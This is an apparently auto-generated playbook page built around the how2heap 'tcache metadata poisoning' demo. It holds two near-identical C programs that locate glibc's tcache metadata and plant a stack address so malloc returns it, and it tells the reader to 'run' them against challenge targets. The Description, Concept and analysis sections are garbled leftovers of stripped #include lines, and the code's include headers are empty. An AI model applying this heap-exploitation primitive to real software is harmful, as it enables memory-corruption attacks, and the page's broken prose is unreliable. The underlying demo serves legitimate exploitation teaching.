# tcache metadata poisoning

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-938D72B13A1A6287`
> Repository: shellphish/how2heap
> Original path: glibc_2.27/tcache_metadata_poisoning.c
> Source: https://github.com/shellphish/how2heap/blob/0205b88e1da730f582de259f59638b10da4956e7/glibc_2.27/tcache_metadata_poisoning.c
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

include  include  include  include  define TCACHE_BINS 64 define HEADER_SIZE 0x10

## Concept

include  include  include  include  define TCACHE_BINS 64 define HEADER_SIZE 0x10

## Objective

Use the documented tcache metadata poisoning script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- tcache metadata poisoning
- miscellaneous

## Phases

### analysis: Review the documented script

include  include  include  include  define TCACHE_BINS 64 define HEADER_SIZE 0x10

**Expected:** The script's inputs and assumptions match the target.

### exploitation: tcache metadata poisoning

Run the documented tcache metadata poisoning script with challenge-specific values.

```c
#include 
#include 
#include 
#include 

// Tcache metadata poisoning attack
// ================================
//
// By controlling the metadata of the tcache an attacker can insert malicious
// pointers into the tcache bins. This pointer then can be easily accessed by
// allocating a chunk of the appropriate size.

// By default there are 64 tcache bins
#define TCACHE_BINS 64
// The header of a heap chunk is 0x10 bytes in size
#define HEADER_SIZE 0x10

// This is the `tcache_perthread_struct` (or the tcache metadata)
struct tcache_metadata {
  char counts[TCACHE_BINS];
  void *entries[TCACHE_BINS];
};

int main() {
  // Disable buffering
  setbuf(stdin, NULL);
  setbuf(stdout, NULL);

  uint64_t stack_target = 0x1337;

  puts("This example demonstrates what an attacker can achieve by controlling\n"
       "the metadata chunk of the tcache.\n");
  puts("First we have to allocate a chunk to initialize the stack. This chunk\n"
       "will also serve as the relative offset to calculate the base of the\n"
       "metadata chunk.");
  uint64_t *victim = malloc(0x10);
  printf("Victim chunk is at: %p.\n\n", victim);

  long metadata_size = sizeof(struct tcache_metadata);
  printf("Next we have to calculate the base address of the metadata struct.\n"
         "The metadata struct itself is %#lx bytes in size. Additionally we\n"
         "have to subtract the header of the victim chunk (so an extra 0x10\n"
         "bytes).\n",
         sizeof(struct tcache_metadata));
  struct tcache_metadata *metadata =
      (struct tcache_metadata *)((long)victim - HEADER_SIZE - metadata_size);
  printf("The tcache metadata is located at %p.\n\n", metadata);

  puts("Now we manipulate the metadata struct and insert the target address\n"
       "in a chunk. Here we choose the second tcache bin.\n");
  metadata->counts[1] = 1;
  metadata->entries[1] = &stack_target;

  uint64_t *evil = malloc(0x20);
  printf("Lastly we malloc a chunk of size 0x20, which corresponds to the\n"
         "second tcache bin. The returned pointer is %p.\n",
         evil);
  assert(evil == &stack_target);
}
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: tcache metadata poisoning

Run the documented tcache metadata poisoning script with challenge-specific values.

```c
#include 
#include 
#include 
#include 

// Tcache metadata poisoning attack
// ================================
//
// By controlling the metadata of the tcache an attacker can insert malicious
// pointers into the tcache bins. This pointer then can be easily accessed by
// allocating a chunk of the appropriate size.

// By default there are 64 tcache bins
#define TCACHE_BINS 64
// The header of a heap chunk is 0x10 bytes in size
#define HEADER_SIZE 0x10

// This is the `tcache_perthread_struct` (or the tcache metadata)
struct tcache_metadata {
  uint16_t counts[TCACHE_BINS];
  void *entries[TCACHE_BINS];
};

int main() {
  // Disable buffering
  setbuf(stdin, NULL);
  setbuf(stdout, NULL);

  uint64_t stack_target = 0x1337;

  puts("This example demonstrates what an attacker can achieve by controlling\n"
       "the metadata chunk of the tcache.\n");
  puts("First we have to allocate a chunk to initialize the stack. This chunk\n"
       "will also serve as the relative offset to calculate the base of the\n"
       "metadata chunk.");
  uint64_t *victim = malloc(0x10);
  printf("Victim chunk is at: %p.\n\n", victim);

  long metadata_size = sizeof(struct tcache_metadata);
  printf("Next we have to calculate the base address of the metadata struct.\n"
         "The metadata struct itself is %#lx bytes in size. Additionally we\n"
         "have to subtract the header of the victim chunk (so an extra 0x10\n"
         "bytes).\n",
         sizeof(struct tcache_metadata));
  struct tcache_metadata *metadata =
      (struct tcache_metadata *)((long)victim - HEADER_SIZE - metadata_size);
  printf("The tcache metadata is located at %p.\n\n", metadata);

  puts("Now we manipulate the metadata struct and insert the target address\n"
       "in a chunk. Here we choose the second tcache bin.\n");
  metadata->counts[1] = 1;
  metadata->entries[1] = &stack_target;

  uint64_t *evil = malloc(0x20);
  printf("Lastly we malloc a chunk of size 0x20, which corresponds to the\n"
         "second tcache bin. The returned pointer is %p.\n",
         evil);
  assert(evil == &stack_target);
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `shellphish/how2heap`
- Path: `glibc_2.27/tcache_metadata_poisoning.c`
- Commit: `0205b88e1da730f582de259f59638b10da4956e7`
- URL: https://github.com/shellphish/how2heap/blob/0205b88e1da730f582de259f59638b10da4956e7/glibc_2.27/tcache_metadata_poisoning.c
- Source: https://github.com/shellphish/how2heap/blob/0205b88e1da730f582de259f59638b10da4956e7/glibc_2.31/tcache_metadata_poisoning.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
